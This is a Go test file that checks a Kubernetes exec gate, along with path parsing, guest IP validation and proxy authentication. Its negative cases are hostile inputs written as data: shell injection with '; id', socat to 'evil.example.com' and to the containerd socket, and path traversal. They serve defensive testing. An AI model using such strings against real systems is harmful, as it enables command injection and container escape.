package subresources

import (
	"net/http"
	"net/http/httptest"
	"net/netip"
	"os"
	"os/exec"
	"regexp"
	"strings"
	"testing"

	swiftv1alpha1 "github.com/kubeswift-io/kubeswift/api/swift/v1alpha1"
)

// chartGate reads what kubeswift-controller-exec-gate allows from the chart, so
// the commands and the gate cannot drift apart: the patterns of the bridges,
// and the debug script and the pattern of its argument.
type chartGate struct {
	bridges   []*regexp.Regexp
	debug     string
	debugName *regexp.Regexp
}

func readGate(t *testing.T) chartGate {
	t.Helper()
	b, err := os.ReadFile("../../charts/kubeswift/templates/controller-manager/subresources.yaml")
	if err != nil {
		t.Fatal(err)
	}
	var g chartGate
	for _, m := range regexp.MustCompile(`command\[2\]\.matches\(r'([^']+)'\)`).FindAllStringSubmatch(string(b), -1) {
		g.bridges = append(g.bridges, regexp.MustCompile(m[1]))
	}
	script := regexp.MustCompile(`command\[2\] == r'([^']+)'`).FindStringSubmatch(string(b))
	name := regexp.MustCompile(`command\[4\]\.matches\(r'([^']+)'\)`).FindStringSubmatch(string(b))
	if len(g.bridges) != 3 || script == nil || name == nil {
		t.Fatalf("want 3 bridge patterns and the debug command in the chart, got %d, %v, %v", len(g.bridges), script, name)
	}
	g.debug, g.debugName = script[1], regexp.MustCompile(name[1])
	return g
}

func (g chartGate) allows(command []string) bool {
	if len(command) == 5 {
		return command[2] == g.debug && command[3] == "debug" && g.debugName.MatchString(command[4])
	}
	if len(command) != 3 {
		return false
	}
	for _, re := range g.bridges {
		if re.MatchString(command[2]) {
			return true
		}
	}
	return false
}

func TestCommandsPassTheGate(t *testing.T) {
	g := readGate(t)
	sh := func(c string) []string { return []string{"sh", "-c", c} }
	for _, cmd := range [][]string{
		sh(ConsoleBridge("field-testing", "vm-1")),
		sh(ConsoleBridge("a", "b.c")),
		sh(PortBridge(netip.MustParseAddr("192.168.99.10"), 22)),
		sh(PortBridge(netip.MustParseAddr("10.244.3.7"), 65535)),
		sh(AgentBridge("ci", "pool-slot-x7k2p")),
		DebugCommand("field-testing", "vm-1.a"),
	} {
		if !g.allows(cmd) {
			t.Errorf("gate refuses %q", cmd)
		}
	}
	for _, cmd := range [][]string{
		sh(ConsoleBridge("ns", "x") + "; id"),
		sh("exec socat - TCP4:192.168.99.10:22; id"),
		sh("exec socat - TCP4:evil.example.com:22"),
		sh("exec socat - UNIX-CONNECT:/run/containerd/containerd.sock"),
		sh("exec socat - TCP4:192.168.99.10:22,fork"),
		sh("sh"),
		sh(AgentBridge("ns", "x") + ",fork"),
		sh(strings.ReplaceAll(AgentBridge("ns", "x"), "run/ns-x", "run/../../../run/x")),
		sh(debugScript),
		{"sh", "-c", debugScript + "; id", "debug", "ns-x"},
		{"sh", "-c", debugScript, "debug", "../../etc"},
		{"sh", "-c", debugScript, "debug", `x"; id`},
	} {
		if g.allows(cmd) {
			t.Errorf("gate allows %q", cmd)
		}
	}
}

// The debug script runs under a POSIX shell and reports without failing when
// the guest has nothing to show.
func TestDebugScriptRuns(t *testing.T) {
	cmd := DebugCommand("no-such-ns", "no-such-guest")
	out, err := exec.Command(cmd[0], cmd[1:]...).CombinedOutput()
	if err != nil {
		t.Fatalf("%v\n%s", err, out)
	}
	for _, want := range []string{"--- Runtime directory contents ---", "serial.sock: NOT FOUND", "--- Hypervisor command line", "--- Runtime intent ---"} {
		if !strings.Contains(string(out), want) {
			t.Errorf("no %q in:\n%s", want, out)
		}
	}
}

func TestParseStreamPath(t *testing.T) {
	base := "/apis/" + Group + "/" + Version + "/namespaces/"
	for path, want := range map[string]string{
		base + "ns/swiftguests/vm/console":     "ns vm swiftguests/console",
		base + "ns/swiftguests/vm/portforward": "ns vm swiftguests/portforward",
		base + "ns/swiftguests/vm/debug":       "ns vm swiftguests/debug",
		base + "ns/swiftsandboxes/sb/exec":     "ns sb swiftsandboxes/exec",
		base + "ns/swiftguests/vm/exec":        "",
		base + "ns/swiftsandboxes/sb/debug":    "",
		base + "ns/swiftsandboxes/vm/console":  "",
		base + "ns/swiftguests/vm":             "",
		base + "ns/swiftguests/vm/console/x":   "",
		base + "/swiftguests/vm/console":       "",
	} {
		ns, name, sub, ok := parseStreamPath(path)
		got := ""
		if ok {
			got = strings.Join([]string{ns, name, sub}, " ")
		}
		if got != want {
			t.Errorf("%s: got %q want %q", path, got, want)
		}
	}
}

func TestGuestIP(t *testing.T) {
	g := func(ip string) *swiftv1alpha1.SwiftGuest {
		x := &swiftv1alpha1.SwiftGuest{}
		if ip != "" {
			x.Status.Network = &swiftv1alpha1.GuestNetworkStatus{PrimaryIP: ip}
		}
		return x
	}
	if ip, err := GuestIP(g("192.168.99.12")); err != nil || ip.String() != "192.168.99.12" {
		t.Errorf("good IP: %v %v", ip, err)
	}
	for _, bad := range []string{"", "127.0.0.1", "0.0.0.0", "fd00::1", "224.0.0.1", "192.168.99.12; id", "host"} {
		if _, err := GuestIP(g(bad)); err == nil {
			t.Errorf("accepted %q", bad)
		}
	}
}

func TestStreamsNeedTheAPIServer(t *testing.T) {
	s := &Server{}
	s.proxy.Store(&frontProxy{userHeaders: []string{"X-Remote-User"}})
	req := httptest.NewRequest(http.MethodGet, "/apis/"+Group+"/"+Version+"/namespaces/ns/swiftguests/vm/console", nil)
	req.Header.Set("X-Remote-User", "system:admin")
	rec := httptest.NewRecorder()
	s.handler().ServeHTTP(rec, req)
	if rec.Code != http.StatusUnauthorized {
		t.Fatalf("a request without the front-proxy certificate got %d, want 401", rec.Code)
	}
	rec = httptest.NewRecorder()
	s.handler().ServeHTTP(rec, httptest.NewRequest(http.MethodGet, "/apis/"+Group+"/"+Version, nil))
	if rec.Code != http.StatusOK || !strings.Contains(rec.Body.String(), "swiftguests/console") {
		t.Fatalf("discovery: %d %s", rec.Code, rec.Body.String())
	}
}
